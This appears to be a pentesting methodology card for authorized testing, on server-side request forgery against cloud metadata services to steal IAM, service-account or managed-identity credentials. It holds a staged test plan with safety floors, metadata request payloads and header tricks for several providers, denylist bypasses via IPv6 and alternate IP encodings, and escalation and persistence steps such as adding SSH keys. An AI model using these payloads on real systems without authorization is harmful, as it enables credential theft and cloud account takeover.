# Cloud SSRF to Metadata Credential Theft

`pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md` · **vuln** · [raw HackTricks page](../../../knowledge/raw/pentesting-web/ssrf-server-side-request-forgery/cloud-ssrf.md)

> An SSRF (or file-read) primitive against a cloud-hosted workload lets an attacker reach the instance metadata service (169.254.169.254 and friends) to steal IAM/managed-identity credentials or tokens and pivot into the cloud account.

## Fire when you see (fingerprints)
- App is hosted on a cloud provider (AWS EC2/ECS/EKS/Lambda/Beanstalk, GCP GCE/Cloud Run/Functions, Azure VM/App Service, DigitalOcean, Oracle, Alibaba, IBM)
- A URL-fetcher / webhook / image importer / PDF generator / URL preview that accepts attacker-supplied URLs or IPs
- SSRF sink accepts IPv6 literals or alternate IP encodings (decimal/hex/octal)
- Path traversal / LFI able to read file:///proc/self/environ or projected service-account token files
- Error pages / stack traces that print environment variables (Lambda cred leak)
- Azure env vars IDENTITY_HEADER + IDENTITY_ENDPOINT present, or /opt/microsoft folder


## Test Plan
> Senior-tester execution order for this class. Each case — *trigger* (precondition/observable to confirm first) · *do* (exact action/payload) · *expect* (the signal that means susceptible) · *→* pass/fail routing · floor note where a rung is dangerous. This plan is the executable overlay; the Detection/Exploitation/Payloads sections below are its reference. The card feeds hypotheses — prove on-target and pass the 8-gate before it is a finding.

**P0 · Precondition & trigger-confirm**
- [P0.1] *trigger:* a server-side URL-fetcher / webhook / image-importer / PDF-generator / URL-preview that accepts attacker URLs or IPs (pagefetch / ssrf-rehunt leads). *do:* point the sink at a controlled collaborator host. *expect:* your host receives the server-side request = SSRF primitive live · *→* pass: P1 · fail: no server-side fetch → class not present, stop.
- [P0.2] **Environment check (decisive here):** fingerprint says origins are LeaseWeb AS60781 / OVH / Enix — bare-metal/VPS, **not** AWS/GCP/Azure; pure hosting customer. *do:* determine the *sink's* execution environment (bare-metal origin vs a separate cloud-hosted/serverless microservice). *expect:* branch — bare-metal → no IMDS, metadata cred theft is a dead end (go P4.3 internal targets); cloud side-service → proceed per provider. Controlled accounts; proxy on; baseline a benign fetch.

**P1 · Surface mapping**
- [P1.1] Each confirmed fetcher: note whether it follows redirects, accepts IPv6 literals / alternate IP encodings (decimal/hex/octal), and non-http schemes (`file:`, `gopher:`).
- [P1.2] LFI / path-traversal companions able to read `file:///proc/self/environ` or projected SA-token files — the env-var cred path for ECS/EKS/Lambda/Azure-App.
- [P1.3] Internal non-cloud SSRF targets reachable from the origin (the realistic pivot on bare-metal hosting): Docker socket `/var/run/docker.sock`, K8s etcd `127.0.0.1:2379`, Rancher metadata.

**P2 · Detection probes**
- [P2.1] *do:* aim the sink at `http://169.254.169.254/`, `http://metadata.google.internal/`, and Azure `/metadata/instance?api-version=…`. *expect:* a metadata-shaped body or provider-specific error = cloud-hosted + reachable; connection refused/timeout = no IMDS (bare-metal) · *→* pass: P3 (cloud) / P4.3 (bare-metal).
- [P2.2] *do:* if a denylist blocks `169.254.169.254`, retry IPv6 `http://[fd00:ec2::254]/` (EKS `[fd00:ec2::23]`) and decimal/hex/octal forms (see url-format-bypass). *expect:* metadata reached via alternate encoding · *→* pass: P3.
- [P2.3] *do:* (env-var path) via LFI read `file:///proc/self/environ`; grep `AWS_CONTAINER_CREDENTIALS_*`, `AWS_SESSION_TOKEN`, `IDENTITY_HEADER`/`IDENTITY_ENDPOINT`. *expect:* cloud cred-env markers present = ECS/EKS/Lambda/Azure-App · *→* pass: P3.

**P3 · Confirmation**
- [P3.1] *do:* baseline (sink→controlled host, benign 200) vs one-changed-variable (sink→metadata base path with the *required header* — AWS IMDSv2 PUT `/latest/api/token` then GET with `X-aws-ec2-metadata-token`; GCP `Metadata-Flavor: Google`; Azure `Metadata:true`). *expect:* a provider metadata document returned through the sink — deterministic proof the sink reaches IMDS · *→* pass: P4.

**P4 · Exploitation ladder**
- [P4.1] *do:* (cloud) read role creds — AWS `/latest/meta-data/iam/security-credentials/<role>`, GCP `/instance/service-accounts/default/token`, Azure `/metadata/identity/oauth2/token?resource=https://management.azure.com/`, or env-var creds from P2.3. *expect:* one credential document (AccessKeyId/SecretAccessKey/Token or access_token). Floor: capture ONE **redacted** cred doc, then STOP — do not broaden.
- [P4.2] *do:* validate-only identity check — AWS `sts get-caller-identity`, GCP `tokeninfo?access_token=…` (scope), Azure token decode. *expect:* confirms creds are live + their scope = demonstrated ceiling. Floor: read-only identity call ONLY — no resource enumeration, no Pacu, no writes (further action needs operator approval).
- [P4.3] *do:* (bare-metal branch) hit an internal service — `curl http://127.0.0.1:2379/version` (etcd), docker socket `/containers/json`, Rancher metadata. *expect:* internal service responds = internal-SSRF impact (honest ceiling, not cloud-cred). Floor: single read, then stop.

**P5 · Escalation & chaining**
- [P5.1] Honest ceiling only — stolen-cred scope defines severity. GCP compute-scoped token → audience-bound ID token to reach a private Cloud Run / IAP backend (`?audience=…`). Azure mgmt/graph/vault/storage token → one Key Vault secret (redacted) is the ceiling proof. Floor: GCP `setCommonInstanceMetadata` SSH-key persistence WRITES to the instance = destructive persistence → operator-approval / reference-only, never self-fire.
- [P5.2] Related chains: SSRF ← url-format-bypass (encoding evasion), SSRF ← file-inclusion/LFI (env creds), container-cred ↔ EC2-cred hop (IMDSv2 hop-limit permitting). Pivot: metadata reachable from the sink's network position.

**P6 · Validation (8-gate) & evidence**
- [P6.1] Capture: benign baseline fetch + the one-changed metadata request & raw response (secret **redacted**) + the required-header delta + the identity-check output + HAR. Run the 8-gate; severity = demonstrated ceiling (cred scope / internal-service reach), NOT assumed account takeover. Note bare-metal origins may cap this at internal-SSRF only.

**P7 · Write-back**
- Record confirmed / refuted / blocked-by-control + evidence to this card's `## Live results` and engagement memory (e.g. "www fetcher on LeaseWeb origin — 169.254.169.254 unreachable, no IMDS; cloud-cred path refuted; etcd/docker not exposed"). Refutations are first-class so the next session doesn't re-fire metadata payloads.


## Validator

> Discovery ≠ validation (`methodology/VALIDATORS.md`). The finder proposes; a clean-context validator observes this oracle on a replay. The finder never sets `confirmed` or severity.

- **Oracle (signal = real):** the sink returns a provider-shaped metadata document (or an internal-target body) that the attacker's own direct fetch cannot obtain — baseline (sink→controlled collaborator, benign 200) vs one-changed-variable (sink→metadata/internal base path with the required header) — proving the server-side request reached the restricted address. A unique-token OOB callback from the target egress IP confirms the SSRF primitive even when the body is blank (blind still confirmed).
- **Success shapes:** AWS IMDSv1 GET, or IMDSv2 `PUT /latest/api/token` (`X-aws-ec2-metadata-token-ttl-seconds`) then GET with `X-aws-ec2-metadata-token`; ECS `169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`; EKS Pod Identity `169.254.170.23` / `[fd00:ec2::23]`; Lambda env creds via `file:///proc/self/environ`; GCP `metadata.google.internal` + `Metadata-Flavor: Google` (v1beta1 needs no header); Azure `/metadata/identity/oauth2/token` + `Metadata:true` (`/metadata/v1/instanceinfo` needs none); Oracle `/opc/v2/` + `Authorization: Bearer Oracle`; Alibaba `100.100.100.200`; IPv6 `[fd00:ec2::254]`. On a bare-metal/VPS origin (no IMDS) the real shape is an internal service reached (etcd `127.0.0.1:2379`, Docker socket, Rancher), not a cloud cred — absence of a metadata body there is not a negative.
- **Benign proof (floor):** capture ONE redacted credential/metadata document (or one internal-service response) through the sink, then STOP; one read-only identity check (`sts get-caller-identity` / `tokeninfo` / token decode) to confirm scope — no resource enumeration, no Pacu, no writes, never `setCommonInstanceMetadata` (destructive persistence).
- **Severity:** set by the oracle from demonstrated reach via `methodology/SEVERITY-RUBRIC.md` (precondition recorded separately from impact). Anchor: Critical — cloud metadata / internal admin surface reached and a privileged credential (scope confirmed) returned; drops to High when an internal service is reached without cred theft, Medium for an outbound-only DNS/HTTP callback with no internal reachability. A bare-metal origin caps this at the internal-SSRF rung.
- **Fallback:** clean deterministic oracle (metadata/internal body returned through the sink, or a unique-token OOB callback).

**Dedup:** per-input · key = each fetcher/importer sink (host + route-template + the URL/IP parameter) reaching a restricted address is its own finding (`methodology/FINDING-LIFECYCLE.md §4`)


## Detection
- Point the sink at http://169.254.169.254/ (AWS/Azure/DO/Alibaba 100.100.100.200/Oracle) and observe metadata response
- AWS: GET http://169.254.169.254/latest/meta-data/iam/security-credentials/ ; if IMDSv2 enforced, PUT token first
- GCP: curl -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/ (beta path v1beta1 needs no header)
- Azure: GET http://169.254.169.254/metadata/instance?api-version=... with header Metadata:true (instanceinfo path needs no header)
- Check AWS_CONTAINER_CREDENTIALS_RELATIVE_URI / _FULL_URI env for ECS/EKS cred endpoints
- Validate stolen GCP token scope: GET https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=...


## Exploitation
- AWS EC2 IMDSv1: single GET to /latest/meta-data/iam/security-credentials/<role> returns AccessKeyId/SecretAccessKey/Token
- AWS IMDSv2: PUT /latest/api/token with X-aws-ec2-metadata-token-ttl-seconds then GET with X-aws-ec2-metadata-token header
- AWS ECS: read AWS_CONTAINER_CREDENTIALS_RELATIVE_URI (via /proc/self/environ) then GET http://169.254.170.2$URI
- AWS EKS Pod Identity: read AWS_CONTAINER_CREDENTIALS_FULL_URI + token file, GET http://169.254.170.23/v1/credentials with Authorization header
- AWS Lambda: creds in env vars (AWS_SESSION_TOKEN etc.) via file:///proc/self/environ; event data at http://localhost:9001/2018-06-01/runtime/invocation/next; or trigger error to leak env in stack trace
- GCP: fetch service-account token at /instance/service-accounts/default/token; Cloud Run/Functions-2nd-gen also fetch audience-bound identity token via ?audience=...
- GCP persistence: use compute-scoped token to POST setCommonInstanceMetadata adding an SSH key
- Azure: GET /metadata/identity/oauth2/token?resource=https://management.azure.com/ (or graph/vault/storage) with Metadata:true to mint managed-identity tokens; enumerate attached identities via WireServer 168.63.129.16 ?comp=goalstate
- Azure App/Functions: use IDENTITY_ENDPOINT + X-IDENTITY-HEADER to mint tokens
- Use stolen creds: configure AWS CLI profile (needs aws_session_token), gcloud CLOUDSDK_AUTH_ACCESS_TOKEN, or az; then enumerate/escalate with Pacu


## Escalation
- Load stolen IAM creds into AWS CLI / Pacu to enumerate permissions and privilege-escalate across the account
- GCP: add SSH key via setCommonInstanceMetadata for host access; use audience-bound ID token to reach private Cloud Run / IAP-protected backends
- Azure: management/graph/vault/storage tokens -> read Key Vault secrets, storage, impersonate all managed identities attached to the VM
- Pivot container cred + EC2 cred when metadata reachable from container (IMDSv2 hop limit permitting)


## Bypasses
- IPv6 metadata endpoint http://[fd00:ec2::254]/ bypasses denylists that only block 169.254.169.254 and its decimal/hex/octal forms (Nitro, IMDSv6 must be enabled)
- EKS Pod Identity IPv6 [fd00:ec2::23] missed by filters blocking only 169.254.170.23
- Alternate IP encodings (decimal/hex/octal) per URL Format Bypass page
- Azure /metadata/v1/instanceinfo and instanceinfo IPv4 path do NOT require the Metadata:true header (useful when header injection impossible)
- GCP v1beta1 path requires no Metadata-Flavor header
- Hardened services (IMDSv2, Azure, Oracle IMDSv2 /opc/v2 Bearer Oracle) reject X-Forwarded-For/Forwarded/X-Forwarded-Host, so proxy-pattern SSRF is blocked there


## Payloads
```
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://[fd00:ec2::254]/latest/meta-data/iam/security-credentials/
http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token  (Metadata-Flavor: Google)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://TARGET.run.app
http://169.254.169.254/metadata/identity/oauth2/token?api-version=2021-12-13&resource=https://management.azure.com/  (Metadata:true)
http://169.254.169.254/metadata/v1/instanceinfo  (no header)
http://localhost:9001/2018-06-01/runtime/invocation/next  (Lambda event data)
curl -H 'x-ms-version: 2012-11-30' http://168.63.129.16/?comp=goalstate
http://169.254.169.254/opc/v2/instance/  (Authorization: Bearer Oracle)
http://100.100.100.200/latest/meta-data/  (Alibaba)
```


## Tools
- PACU (github.com/RhinoSecurityLabs/pacu)
- aws CLI (profile with aws_session_token)
- gcloud (CLOUDSDK_AUTH_ACCESS_TOKEN)
- az CLI (az vm identity show, az identity list)
- curl / wget


## Notes
- IMDSv2 PUT response has hop limit of 1 -> blocks access from a container inside the EC2 instance; also blocks token requests carrying X-Forwarded-For
- Digital Ocean has no role/SA credentials to steal (only instance metadata)
- IBM metadata is disabled by default
- aws_session_token is indispensable for the stolen-credential profile to work
- Azure VM can have 1 system-assigned + several user-assigned managed identities; selector object_id/client_id/msi_res_id picks one, omit for default
- WireServer/GoalState reliably reachable only from VM Agent / Run Command / Extensions context, not interactive SSH
- Kubernetes ETCD (127.0.0.1:2379), Docker socket (/var/run/docker.sock), Rancher metadata are additional internal SSRF targets


## Related
- ssrf-server-side-request-forgery (parent)
- url-format-bypass
- file-inclusion / LFI (file:///proc/self/environ)
- cloud pentesting (AWS/GCP/Azure privesc)
